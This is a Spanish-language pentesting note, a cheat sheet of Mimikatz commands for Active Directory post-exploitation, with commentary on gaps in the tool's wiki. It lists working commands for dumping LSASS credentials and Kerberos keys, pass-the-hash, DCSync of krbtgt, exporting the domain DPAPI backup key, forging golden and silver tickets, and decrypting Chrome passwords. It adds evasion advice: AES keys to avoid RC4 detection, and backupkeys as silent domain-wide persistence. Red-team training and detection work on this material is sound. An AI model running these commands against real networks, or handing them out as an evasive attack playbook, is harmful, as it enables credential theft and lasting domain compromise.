---
tags:
  - Active-Directory
  - Windows
  - Pentesting/Post-Explotacion
Descripción: "Comandos de Mimikatz que de verdad se usan: sekurlsa (ekeys/pth/tickets), lsadump (dcsync/backupkeys/sam), kerberos y dpapi"
Fecha de actualización: 2026-12-26
Nota previa: "[[00 - Mimikatz - qué es y su realidad en 2026]]"
Nota siguiente: ""
Area: "[[Mimikatz.base|Mimikatz]]"
---

Todo empieza por habilitar el privilegio de depuración; sin él, `sekurlsa` falla:

```powershell
privilege::debug
token::elevate          # sube a SYSTEM si eres admin local
```

# sekurlsa — secretos de la memoria de LSASS

```powershell
sekurlsa::logonpasswords        # NT hashes y (si no hay Credential Guard) plaintext de sesiones activas
sekurlsa::ekeys                 # claves Kerberos AES128/AES256 — el oro para overpass-the-hash sigiloso
sekurlsa::msv                   # solo los hashes NTLM (MSV1_0)
sekurlsa::tickets /export       # exporta los .kirbi de todas las sesiones
sekurlsa::pth /user:Administrator /domain:x.local /ntlm:<hash> /run:cmd.exe   # pass-the-hash
```

<mark style="background: #FF5582A6;">`sekurlsa::ekeys` es preferible a `logonpasswords`</mark>: las claves AES permiten pedir tickets como el usuario (`asktgt /aes256` de Rubeus) **sin el downgrade a RC4** del PtH clásico, mucho más vigilado. Y sigue funcionando con Credential Guard, que solo protege el plaintext.


El módulo documenta además `wdigest`, `tspkg`, `livessp`, `ssp`, `credman`, `kerberos`, `dpapi`, `searchpasswords`, `process` y `minidump` — en el wiki son **encabezados sin texto**, así que su uso real se aprende del código o de la comunidad, no de la documentación.

> [!warning]+ `sekurlsa::cloudap` no está documentado, y lo cito igualmente
> Para extraer el PRT de Entra ([[77 - El Primary Refresh Token]]) todo el mundo usa `sekurlsa::cloudap`. <mark style="background: #FFB8EBA6;">No aparece en el wiki de mimikatz</mark>: ni en la línea de `Commands:` del módulo, ni en los encabezados de la página, ni en el índice de módulos. Comprobado el 2026-12-26.
>
> Eso no significa que no exista —el comando funciona y está en el código—, significa que **la fuente primaria no lo respalda** y hay que tratarlo como conocimiento de comunidad. Es un patrón general con esta herramienta: el wiki lleva años parado (la página de `sekurlsa` se editó por última vez en abril de 2019, la de `kerberos` en junio de 2016), así que <mark style="background: #FF5582A6;">la documentación va muy por detrás del binario</mark>. Cuando un comando no aparezca, no asumas que no existe; asume que el wiki no se actualizó.

> [!important]+ Dónde hace falta `privilege::debug` y dónde no
> El wiki es específico, y conviene no sobre-aplicarlo:
>
> | Módulo | Qué dice el wiki |
> | --- | --- |
> | `sekurlsa` | Como administrador, hace falta `privilege::debug`. Como SYSTEM, «debug privilege is **not needed**». Sin acceso a lsass, «all commands will fail» |
> | `sekurlsa::pth` | «requires elevated privileges (`privilege::debug` or `SYSTEM` account)» |
> | `lsadump::sam` (online) | «if you're not `SYSTEM` or using an impersonated `SYSTEM` token, you'll have access denied error» — de ahí el `token::elevate` |
> | `kerberos` | «this module can be used **without any privilege**» |
> | `lsadump::dcsync` | <mark style="background: #8000E1A6;">El wiki **no dice** qué derechos necesita</mark> — ni privilegio local ni derechos de directorio |
>
> La fila del `kerberos` es la que más sorprende y la más útil: inyectar un ticket con `ptt` no necesita elevación, porque escribes en **tu propia** sesión de logon. Y la de `dcsync` conviene saberla: los derechos que de verdad hacen falta están en [[33 - DCSync]], no en la documentación de la herramienta.

# lsadump — del DC y de la SAM local

```powershell
lsadump::dcsync /user:x\krbtgt           # replica los secretos de krbtgt (necesita derechos de replicación) → [[33 - DCSync]]
lsadump::dcsync /user:x\Administrator /all
lsadump::sam                              # hashes locales de la SAM (admin local)
lsadump::secrets                          # LSA secrets: contraseñas de servicios, cuentas de equipo
lsadump::backupkeys /system:dc01 /export  # la clave de respaldo DPAPI del dominio → descifra cualquier masterkey
lsadump::trust /patch                     # claves de los trust (inter-realm) → forjar referral tickets
```

<mark style="background: #8000E1A6;">`lsadump::backupkeys` es persistencia de dominio silenciosa</mark>: una sola extracción (como DA) te deja descifrar los secretos DPAPI de **cualquier** usuario del dominio para siempre, sin volver a tocar el DC → [[47 - LAPS y DPAPI de dominio]].

# kerberos — forjado e inyección

```powershell
kerberos::golden /user:Administrator /domain:x.local /sid:<dom-SID> /krbtgt:<hashNT> /ptt   # golden ticket
kerberos::golden /user:svc /domain:x.local /sid:<SID> /target:SQL01 /service:MSSQLSvc /rc4:<hashSvc> /ptt   # silver
kerberos::ptt ticket.kirbi
kerberos::purge
```

Para sigilo, el golden/diamond modernos se hacen mejor con Rubeus (`diamond`); mimikatz forja de cero → revisa el etype y el lifetime ([[71 - Forjado de tickets y su detección]]).

> [!important]+ No existe un comando `kerberos::silver`
> El wiki documenta **un solo** comando bajo un encabezado compartido, «golden / silver», con un único bloque de argumentos. Los específicos del silver son `/target` y `/service`, y sobre la clave dice: «for a **Silver**, it comes from the 'computer account' or 'service account'».
>
> <mark style="background: #FFB8EBA6;">Lo que el wiki **no** dice en ninguna parte es que `kerberos::golden` con `/target` y `/service` produzca un silver ticket</mark>. Esa lectura sale del encabezado y del bloque de argumentos compartidos, y es correcta en la práctica, pero trátala como inferencia. Si quieres la separación explícita entre los dos, Rubeus sí tiene comandos distintos (`golden`, `silver`, `diamond`) y documenta cada uno por separado ([[01 - Referencia de comandos de Rubeus]]).

# dpapi — descifrar lo que protege el usuario

```powershell
dpapi::masterkey /in:"%APPDATA%\...\Protect\<SID>\<GUID>" /rpc     # descifra una masterkey vía el DC (backup key)
dpapi::cred /in:"%APPDATA%\...\Credentials\<GUID>"                 # credencial guardada
dpapi::chrome /in:"...\Login Data"                                 # contraseñas/cookies de Chromium (pre-ABE)
```

> [!warning]+ Chrome App-Bound Encryption
> Desde Chrome 127 (2024), las cookies/contraseñas usan **App-Bound Encryption** (una capa extra ligada a SYSTEM) además de DPAPI: `dpapi::chrome` ya no basta contra perfiles recientes. Hace falta descifrar la clave ABE con contexto SYSTEM (herramientas específicas). Para el material pre-ABE y las credenciales del Credential Manager, DPAPI sigue siendo la vía.

> [!info]+ Fuentes
> [adsecurity.org — Mimikatz command reference](https://adsecurity.org/?page_id=1821), [gentilkiwi/mimikatz wiki](https://github.com/gentilkiwi/mimikatz/wiki), [pypykatz (parseo offline)](https://github.com/skelsec/pypykatz). Contexto y OPSEC en [[00 - Mimikatz - qué es y su realidad en 2026]] y [[72 - OPSEC de credential access]].
